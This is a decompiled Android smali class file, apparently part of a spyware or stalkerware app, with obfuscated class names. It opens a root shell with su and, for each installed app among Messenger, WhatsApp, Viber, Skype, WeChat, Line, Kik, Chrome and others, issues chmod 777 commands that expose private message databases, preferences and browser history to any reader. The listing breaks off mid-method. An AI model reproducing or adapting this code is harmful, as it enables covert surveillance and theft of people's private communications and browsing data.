.class public abstract Lt/e;
.super Ljava/lang/Object;
.source "SourceFile"


# direct methods
.method public static a(Landroid/content/Context;Z)V
    .locals 8

    .line 1
    const-string v0, "chmod 777 "

    .line 2
    .line 3
    const-string v1, "chmod -R 777  "

    .line 4
    .line 5
    invoke-static {p0}, Ln1/f;->z0(Landroid/content/Context;)Z

    .line 6
    .line 7
    .line 8
    invoke-static {p0}, Ln1/g;->n0(Landroid/content/Context;)Z

    .line 9
    .line 10
    .line 11
    const/4 v2, 0x0

    .line 12
    :try_start_0
    invoke-static {}, Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;

    .line 13
    .line 14
    .line 15
    move-result-object v3

    .line 16
    const-string v4, "su"

    .line 17
    .line 18
    invoke-virtual {v3, v4}, Ljava/lang/Runtime;->exec(Ljava/lang/String;)Ljava/lang/Process;

    .line 19
    .line 20
    .line 21
    move-result-object v3
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_2
    .catchall {:try_start_0 .. :try_end_0} :catchall_2

    .line 22
    :try_start_1
    new-instance v4, Ljava/io/DataOutputStream;

    .line 23
    .line 24
    invoke-virtual {v3}, Ljava/lang/Process;->getOutputStream()Ljava/io/OutputStream;

    .line 25
    .line 26
    .line 27
    move-result-object v5

    .line 28
    invoke-direct {v4, v5}, Ljava/io/DataOutputStream;-><init>(Ljava/io/OutputStream;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_1

    .line 29
    .line 30
    .line 31
    :try_start_2
    const-string v2, "com.facebook.orca"

    .line 32
    .line 33
    invoke-static {p0, v2}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 34
    .line 35
    .line 36
    move-result v2
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 37
    const-string v5, "; \n"

    .line 38
    .line 39
    if-eqz v2, :cond_0

    .line 40
    .line 41
    :try_start_3
    const-string v2, "/data/data/com.facebook.orca/databases/"

    .line 42
    .line 43
    const-string v6, "chmod -R 777 /data/data/com.facebook.orca \n"

    .line 44
    .line 45
    invoke-virtual {v4, v6}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 46
    .line 47
    .line 48
    const-string v6, "chmod -R 777 /data/data/com.facebook.orca/files \n"

    .line 49
    .line 50
    invoke-virtual {v4, v6}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 51
    .line 52
    .line 53
    new-instance v6, Ljava/lang/StringBuilder;

    .line 54
    .line 55
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    .line 56
    .line 57
    .line 58
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 59
    .line 60
    .line 61
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 62
    .line 63
    .line 64
    invoke-virtual {v6, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 65
    .line 66
    .line 67
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 68
    .line 69
    .line 70
    move-result-object v6

    .line 71
    invoke-virtual {v4, v6}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 72
    .line 73
    .line 74
    new-instance v6, Ljava/lang/StringBuilder;

    .line 75
    .line 76
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    .line 77
    .line 78
    .line 79
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 80
    .line 81
    .line 82
    const-string v2, "prefs_db"

    .line 83
    .line 84
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 85
    .line 86
    .line 87
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 88
    .line 89
    .line 90
    move-result-object v2

    .line 91
    new-instance v6, Ljava/lang/StringBuilder;

    .line 92
    .line 93
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    .line 94
    .line 95
    .line 96
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 97
    .line 98
    .line 99
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 100
    .line 101
    .line 102
    invoke-virtual {v6, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 103
    .line 104
    .line 105
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 106
    .line 107
    .line 108
    move-result-object v1

    .line 109
    invoke-virtual {v4, v1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 110
    .line 111
    .line 112
    goto :goto_0

    .line 113
    :catchall_0
    move-exception p0

    .line 114
    move-object v2, v4

    .line 115
    goto/16 :goto_4

    .line 116
    .line 117
    :catch_0
    move-exception p1

    .line 118
    move-object v2, v4

    .line 119
    goto/16 :goto_2

    .line 120
    .line 121
    :cond_0
    :goto_0
    const-string v1, "com.android.chrome"

    .line 122
    .line 123
    invoke-static {p0, v1}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 124
    .line 125
    .line 126
    move-result v1

    .line 127
    if-eqz v1, :cond_1

    .line 128
    .line 129
    const-string v1, "chmod -R 777  /data/data/com.android.chrome; \n"

    .line 130
    .line 131
    invoke-virtual {v4, v1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 132
    .line 133
    .line 134
    const-string v1, "chmod 777  /data/data/com.android.chrome/app_chrome; \n"

    .line 135
    .line 136
    invoke-virtual {v4, v1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 137
    .line 138
    .line 139
    const-string v1, "chmod 777  /data/data/com.android.chrome/app_chrome/Default; \n"

    .line 140
    .line 141
    invoke-virtual {v4, v1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 142
    .line 143
    .line 144
    const-string v1, "chmod 777  /data/data/com.android.chrome/app_chrome/Default/History; \n"

    .line 145
    .line 146
    invoke-virtual {v4, v1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 147
    .line 148
    .line 149
    :cond_1
    const-string v1, "com.sec.android.app.sbrowser"

    .line 150
    .line 151
    invoke-static {p0, v1}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 152
    .line 153
    .line 154
    move-result v1
    :try_end_3
    .catch Ljava/lang/Exception; {:try_start_3 .. :try_end_3} :catch_0
    .catchall {:try_start_3 .. :try_end_3} :catchall_0

    .line 155
    const-string v2, " \n"

    .line 156
    .line 157
    if-eqz v1, :cond_2

    .line 158
    .line 159
    :try_start_4
    const-string v1, "/data/data/com.sec.android.app.sbrowser/app_sbrowser/Default \n"

    .line 160
    .line 161
    const-string v6, "/data/data/com.sec.android.app.sbrowser/app_sbrowser/Default/History  \n"

    .line 162
    .line 163
    const-string v7, "chmod  777 /data/data/com.sec.android.app.sbrowser \n"

    .line 164
    .line 165
    invoke-virtual {v4, v7}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 166
    .line 167
    .line 168
    const-string v7, "chmod  777 /data/data/com.sec.android.app.sbrowser/app_sbrowser \n"

    .line 169
    .line 170
    invoke-virtual {v4, v7}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 171
    .line 172
    .line 173
    new-instance v7, Ljava/lang/StringBuilder;

    .line 174
    .line 175
    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    .line 176
    .line 177
    .line 178
    invoke-virtual {v7, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 179
    .line 180
    .line 181
    invoke-virtual {v7, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 182
    .line 183
    .line 184
    invoke-virtual {v7, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 185
    .line 186
    .line 187
    invoke-virtual {v7}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 188
    .line 189
    .line 190
    move-result-object v1

    .line 191
    invoke-virtual {v4, v1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 192
    .line 193
    .line 194
    new-instance v1, Ljava/lang/StringBuilder;

    .line 195
    .line 196
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 197
    .line 198
    .line 199
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 200
    .line 201
    .line 202
    invoke-virtual {v1, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 203
    .line 204
    .line 205
    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 206
    .line 207
    .line 208
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 209
    .line 210
    .line 211
    move-result-object v0

    .line 212
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 213
    .line 214
    .line 215
    :cond_2
    const-string v0, "com.whatsapp"

    .line 216
    .line 217
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 218
    .line 219
    .line 220
    move-result v0

    .line 221
    if-eqz v0, :cond_3

    .line 222
    .line 223
    const-string v0, "chmod 777 /data/data/com.whatsapp; \n"

    .line 224
    .line 225
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 226
    .line 227
    .line 228
    const-string v0, "chmod -R 777 /data/data/com.whatsapp/databases/; \n"

    .line 229
    .line 230
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 231
    .line 232
    .line 233
    const-string v0, "chmod -R 777  /data/data/com.whatsapp/shared_prefs; \n"

    .line 234
    .line 235
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 236
    .line 237
    .line 238
    const-string v0, "chmod 777 /data/data/com.whatsapp/files; \n"

    .line 239
    .line 240
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 241
    .line 242
    .line 243
    const-string v0, "chmod -R 777 /data/data/com.whatsapp/files/Avatars; \n"

    .line 244
    .line 245
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 246
    .line 247
    .line 248
    const-string v0, "chmod 777 /data/data/com.whatsapp/databases/msgstore.db-shm; \n"

    .line 249
    .line 250
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 251
    .line 252
    .line 253
    const-string v0, "chmod 777 /data/data/com.whatsapp/databases/msgstore.db-wal; \n"

    .line 254
    .line 255
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 256
    .line 257
    .line 258
    const-string v0, "chmod 777 /data/data/com.whatsapp/databases/msgstore.db \n"

    .line 259
    .line 260
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 261
    .line 262
    .line 263
    :cond_3
    const-string v0, "com.whatsapp.w4b"

    .line 264
    .line 265
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 266
    .line 267
    .line 268
    move-result v0

    .line 269
    if-eqz v0, :cond_4

    .line 270
    .line 271
    const-string v0, "chmod 777 /data/data/com.whatsapp.w4b; \n"

    .line 272
    .line 273
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 274
    .line 275
    .line 276
    const-string v0, "chmod -R 777 /data/data/com.whatsapp.w4b/databases/; \n"

    .line 277
    .line 278
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 279
    .line 280
    .line 281
    const-string v0, "chmod -R 777  /data/data/com.whatsapp.w4b/shared_prefs; \n"

    .line 282
    .line 283
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 284
    .line 285
    .line 286
    const-string v0, "chmod 777 /data/data/com.whatsapp.w4b/files; \n"

    .line 287
    .line 288
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 289
    .line 290
    .line 291
    const-string v0, "chmod -R 777 /data/data/com.whatsapp.w4b/files/Avatars; \n"

    .line 292
    .line 293
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 294
    .line 295
    .line 296
    const-string v0, "chmod 777 /data/data/com.whatsapp.w4b/databases/msgstore.db-shm; \n"

    .line 297
    .line 298
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 299
    .line 300
    .line 301
    const-string v0, "chmod 777 /data/data/com.whatsapp.w4b/databases/msgstore.db-wal; \n"

    .line 302
    .line 303
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 304
    .line 305
    .line 306
    const-string v0, "chmod 777 /data/data/com.whatsapp.w4b/databases/msgstore.db \n"

    .line 307
    .line 308
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 309
    .line 310
    .line 311
    :cond_4
    const-string v0, "kik.android"

    .line 312
    .line 313
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 314
    .line 315
    .line 316
    move-result v0
    :try_end_4
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4} :catch_0
    .catchall {:try_start_4 .. :try_end_4} :catchall_0

    .line 317
    const-string v1, "chmod -R 777 "

    .line 318
    .line 319
    if-eqz v0, :cond_5

    .line 320
    .line 321
    :try_start_5
    const-string v0, "/data/data/kik.android/databases/"

    .line 322
    .line 323
    const-string v6, "chmod 777 /data/data/kik.android; \n"

    .line 324
    .line 325
    invoke-virtual {v4, v6}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 326
    .line 327
    .line 328
    new-instance v6, Ljava/lang/StringBuilder;

    .line 329
    .line 330
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V

    .line 331
    .line 332
    .line 333
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 334
    .line 335
    .line 336
    invoke-virtual {v6, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 337
    .line 338
    .line 339
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 340
    .line 341
    .line 342
    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 343
    .line 344
    .line 345
    move-result-object v0

    .line 346
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 347
    .line 348
    .line 349
    const-string v0, "chmod -R 777 /data/data/kik.android/shared_prefs \n"

    .line 350
    .line 351
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 352
    .line 353
    .line 354
    :cond_5
    const-string v0, "com.bsb.hike"

    .line 355
    .line 356
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 357
    .line 358
    .line 359
    move-result v0

    .line 360
    if-eqz v0, :cond_6

    .line 361
    .line 362
    const-string v0, "/data/data/com.bsb.hike/databases/"

    .line 363
    .line 364
    const-string v2, "chmod 777 /data/data/com.bsb.hike; \n"

    .line 365
    .line 366
    invoke-virtual {v4, v2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 367
    .line 368
    .line 369
    new-instance v2, Ljava/lang/StringBuilder;

    .line 370
    .line 371
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 372
    .line 373
    .line 374
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 375
    .line 376
    .line 377
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 378
    .line 379
    .line 380
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 381
    .line 382
    .line 383
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 384
    .line 385
    .line 386
    move-result-object v2

    .line 387
    invoke-virtual {v4, v2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 388
    .line 389
    .line 390
    new-instance v2, Ljava/lang/StringBuilder;

    .line 391
    .line 392
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 393
    .line 394
    .line 395
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 396
    .line 397
    .line 398
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 399
    .line 400
    .line 401
    const-string v0, "/chats; \n"

    .line 402
    .line 403
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 404
    .line 405
    .line 406
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 407
    .line 408
    .line 409
    move-result-object v0

    .line 410
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 411
    .line 412
    .line 413
    const-string v0, "chmod -R 777 /data/data/com.bsb.hike/shared_prefs; \n"

    .line 414
    .line 415
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 416
    .line 417
    .line 418
    :cond_6
    const-string v0, "com.imo.android.imoim"

    .line 419
    .line 420
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 421
    .line 422
    .line 423
    move-result v0

    .line 424
    if-eqz v0, :cond_7

    .line 425
    .line 426
    const-string v0, "/data/data/com.imo.android.imoim/databases/"

    .line 427
    .line 428
    const-string v2, "chmod 777 /data/data/com.imo.android.imoim; \n"

    .line 429
    .line 430
    invoke-virtual {v4, v2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 431
    .line 432
    .line 433
    new-instance v2, Ljava/lang/StringBuilder;

    .line 434
    .line 435
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 436
    .line 437
    .line 438
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 439
    .line 440
    .line 441
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 442
    .line 443
    .line 444
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 445
    .line 446
    .line 447
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 448
    .line 449
    .line 450
    move-result-object v0

    .line 451
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 452
    .line 453
    .line 454
    const-string v0, "chmod -R 777 /data/data/com.imo.android.imoim/cache;\n "

    .line 455
    .line 456
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 457
    .line 458
    .line 459
    const-string v0, "chmod 777 /data/data/com.imo.android.imoim/files;\n "

    .line 460
    .line 461
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 462
    .line 463
    .line 464
    const-string v0, "chmod -R 777 /data/data/com.imo.android.imoim/files/audio;\n "

    .line 465
    .line 466
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 467
    .line 468
    .line 469
    :cond_7
    const-string v0, "jp.naver.line.android"

    .line 470
    .line 471
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 472
    .line 473
    .line 474
    move-result v0

    .line 475
    if-eqz v0, :cond_8

    .line 476
    .line 477
    const-string v0, "/data/data/jp.naver.line.android/databases/"

    .line 478
    .line 479
    const-string v2, "chmod 777 /data/data/jp.naver.line.android; \n"

    .line 480
    .line 481
    invoke-virtual {v4, v2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 482
    .line 483
    .line 484
    new-instance v2, Ljava/lang/StringBuilder;

    .line 485
    .line 486
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 487
    .line 488
    .line 489
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 490
    .line 491
    .line 492
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 493
    .line 494
    .line 495
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 496
    .line 497
    .line 498
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 499
    .line 500
    .line 501
    move-result-object v0

    .line 502
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 503
    .line 504
    .line 505
    :cond_8
    const-string v0, "com.google.android.talk"

    .line 506
    .line 507
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 508
    .line 509
    .line 510
    move-result v0

    .line 511
    if-eqz v0, :cond_9

    .line 512
    .line 513
    const-string v0, "/data/data/com.google.android.talk/databases"

    .line 514
    .line 515
    const-string v2, "chmod -R 777 /data/data/com.google.android.talk; \n"

    .line 516
    .line 517
    invoke-virtual {v4, v2}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 518
    .line 519
    .line 520
    new-instance v2, Ljava/lang/StringBuilder;

    .line 521
    .line 522
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    .line 523
    .line 524
    .line 525
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 526
    .line 527
    .line 528
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 529
    .line 530
    .line 531
    invoke-virtual {v2, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 532
    .line 533
    .line 534
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 535
    .line 536
    .line 537
    move-result-object v0

    .line 538
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 539
    .line 540
    .line 541
    const-string v0, "chmod -R 777 /data/data/com.google.android.talk/shared_prefs; \n"

    .line 542
    .line 543
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 544
    .line 545
    .line 546
    :cond_9
    const-string v0, "com.skype.raider"

    .line 547
    .line 548
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 549
    .line 550
    .line 551
    move-result v0

    .line 552
    if-eqz v0, :cond_a

    .line 553
    .line 554
    const-string v0, "chmod 777 /data/data/com.skype.raider; \n"

    .line 555
    .line 556
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 557
    .line 558
    .line 559
    const-string v0, "chmod -R 777 /data/data/com.skype.raider/files; \n"

    .line 560
    .line 561
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 562
    .line 563
    .line 564
    const-string v0, "chmod -R 777 /data/data/com.skype.raider/cache; \n"

    .line 565
    .line 566
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 567
    .line 568
    .line 569
    const-string v0, "chmod -R 777 /data/data/com.skype.raider/databases; \n"

    .line 570
    .line 571
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 572
    .line 573
    .line 574
    :cond_a
    const-string v0, "com.viber.voip"

    .line 575
    .line 576
    invoke-static {p0, v0}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 577
    .line 578
    .line 579
    move-result v0

    .line 580
    if-eqz v0, :cond_b

    .line 581
    .line 582
    const-string v0, "chmod 777 /data/data/com.viber.voip; \n"

    .line 583
    .line 584
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 585
    .line 586
    .line 587
    const-string v0, "chmod -R 777 /data/data/com.viber.voip/databases; \n"

    .line 588
    .line 589
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 590
    .line 591
    .line 592
    const-string v0, "chmod 777 /data/data/com.viber.voip/databases/viber_messages; \n"

    .line 593
    .line 594
    invoke-virtual {v4, v0}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 595
    .line 596
    .line 597
    :cond_b
    if-eqz p1, :cond_c

    .line 598
    .line 599
    const-string p1, "com.tencent.mm"

    .line 600
    .line 601
    invoke-static {p0, p1}, Lt/a;->q(Landroid/content/Context;Ljava/lang/String;)Z

    .line 602
    .line 603
    .line 604
    move-result p1

    .line 605
    if-eqz p1, :cond_c

    .line 606
    .line 607
    const-string p1, "chmod 777 /data/data/com.tencent.mm; \n"

    .line 608
    .line 609
    invoke-virtual {v4, p1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 610
    .line 611
    .line 612
    const-string p1, "chmod -R 777 /data/data/com.tencent.mm/MicroMsg; \n"

    .line 613
    .line 614
    invoke-virtual {v4, p1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 615
    .line 616
    .line 617
    const-string p1, "chmod -R 777 /data/data/com.tencent.mm/shared_prefs; \n"

    .line 618
    .line 619
    invoke-virtual {v4, p1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 620
    .line 621
    .line 622
    invoke-static {p0}, Lt/k;->g(Landroid/content/Context;)Ljava/lang/String;

    .line 623
    .line 624
    .line 625
    move-result-object p1

    .line 626
    invoke-virtual {v4, p1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 627
    .line 628
    .line 629
    :cond_c
    const-string p1, "exit;\n"

    .line 630
    .line 631
    invoke-virtual {v4, p1}, Ljava/io/DataOutputStream;->writeBytes(Ljava/lang/String;)V

    .line 632
    .line 633
    .line 634
    invoke-virtual {v4}, Ljava/io/DataOutputStream;->flush()V

    .line 635
    .line 636
    .line 637
    invoke-virtual {v3}, Ljava/lang/Process;->waitFor()I

    .line 638
    .line 639
    .line 640
    invoke-virtual {v3}, Ljava/lang/Process;->destroy()V

    .line 641
    .line 642
    .line 643
    const/4 p1, 0x1

    .line 644
    sput-boolean p1, Ll/c;->Z:Z
    :try_end_5
    .catch Ljava/lang/Exception; {:try_start_5 .. :try_end_5} :catch_0
    .catchall {:try_start_5 .. :try_end_5} :catchall_0

    .line 645
    .line 646
    :try_start_6
    invoke-virtual {v4}, Ljava/io/OutputStream;->close()V

    .line 647
    .line 648
    .line 649
    :goto_1
    invoke-virtual {v3}, Ljava/lang/Process;->destroy()V
    :try_end_6
    .catch Ljava/lang/Exception; {:try_start_6 .. :try_end_6} :catch_3

    .line 650
    .line 651
    .line 652
    goto :goto_3

    .line 653
    :catchall_1
    move-exception p0

    .line 654
    goto :goto_4

    .line 655
    :catch_1
    move-exception p1

    .line 656
    goto :goto_2

    .line 657
    :catchall_2
    move-exception p0

    .line 658
    move-object v3, v2

    .line 659
    goto :goto_4

    .line 660
    :catch_2
    move-exception p1

    .line 661
    move-object v3, v2

    .line 662
    :goto_2
    const/4 v0, 0x0

    .line 663
    :try_start_7
    sput-boolean v0, Ll/c;->Z:Z

    .line 664
    .line 665
    sget-object v0, Ll/c;->N:Ljava/lang/String;

    .line 666
    .line 667
    new-instance v1, Ljava/lang/StringBuilder;

    .line 668
    .line 669
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    .line 670
    .line 671
    .line 672
